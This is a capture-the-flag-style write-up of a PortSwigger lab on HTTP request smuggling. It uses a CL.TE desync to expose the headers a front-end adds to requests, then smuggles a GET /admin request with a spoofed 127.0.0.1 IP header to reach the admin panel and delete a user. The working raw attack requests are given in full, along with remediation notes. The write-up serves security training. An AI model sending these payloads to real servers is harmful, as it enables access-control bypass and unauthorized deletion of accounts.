# Lab: Exploiting HTTP Request Smuggling to Reveal Front-End Request Rewriting

**Category:** HTTP Request Smuggling
**Difficulty:** Practitioner
**Lab link:** https://portswigger.net/web-security/request-smuggling/exploiting/lab-reveal-front-end-request-rewriting

## Overview

Front-end servers (load balancers, reverse proxies, CDNs) frequently
**rewrite** requests before forwarding them to the back-end — adding
headers like `X-Forwarded-For`, `X-Forwarded-Proto`, a client-IP header,
or an internal routing header. You normally can't see these additions,
since they're stripped/overwritten before the back-end's response is sent
back to you. This lab has a request smuggling desync; the goal is to use
it to make the back-end **reflect the raw, rewritten version** of a
request back to you, revealing exactly what the front-end adds or
changes.


## Vulnerability Point Identified

- **Endpoint:** `POST /` (smuggling vector)

## Analysis

1. Confirm the back-end CL.TE desync exists using the standard
   differential-response technique (send a smuggling probe twice and
   observe a 404 on the second send) 

![alt text](screenshots/5.1.png)

2. In Burp Repeater, disable automatic `Content-Length` rewriting.

3. Use Burp Repeater to issue the following request twice.

    POST / HTTP/1.1
    Host: YOUR-LAB-ID.web-security-academy.net
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 124
    Transfer-Encoding: chunked

    0

    POST / HTTP/1.1
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 200
    Connection: close

    search=test
The second response should contain "Search results for" followed by the start of a rewritten HTTP request.

![alt text](screenshots/5.2.png)

4. Make a note of the name of the X-*-IP header in the rewritten request, and use it to access the admin panel:

    POST / HTTP/1.1
    Host: YOUR-LAB-ID.web-security-academy.net
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 143
    Transfer-Encoding: chunked

    0

    GET /admin HTTP/1.1
    X-abcdef-Ip: 127.0.0.1
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 10
    Connection: close

    x=1

![alt text](screenshots/5.3.png)

5. Using the previous response as a reference, change the smuggled request URL to delete the user carlos

![alt text](screenshots/5.4.png)

## Result

Successfully recovering the raw, rewritten version of a request — showing
the header(s) the front-end silently injects — solves the lab. PortSwigger
marks the lab as **Solved** once this is detected.

![alt text](screenshots/5.5.png)

## Key Concepts

- **Request smuggling as a side-channel, not just an access-control
  bypass:** Beyond deleting users or hitting hidden endpoints, smuggling
  can be used purely for **information disclosure** — exposing
  infrastructure details (internal headers, IP ranges, routing logic)
  that are normally invisible to external clients.
- **"Keeping a request open" via an oversized Content-Length:** Declaring
  more body than you actually send causes the back-end to treat
  subsequent connection data as that request's body — a powerful
  primitive for capturing someone/something else's traffic.
- **Echo/diagnostic endpoints are a liability:** Any endpoint that
  reflects unrecognized request data back in its response becomes a
  convenient oracle once smuggling lets you redirect arbitrary traffic
  into it.
- **Remediation:** Same core fixes as other smuggling labs (eliminate the
  CL/TE ambiguity), plus: avoid reflecting raw request content in
  error/diagnostic responses, and treat all infrastructure-added headers
  as sensitive implementation detail that shouldn't be recoverable by a
  client under any circumstance.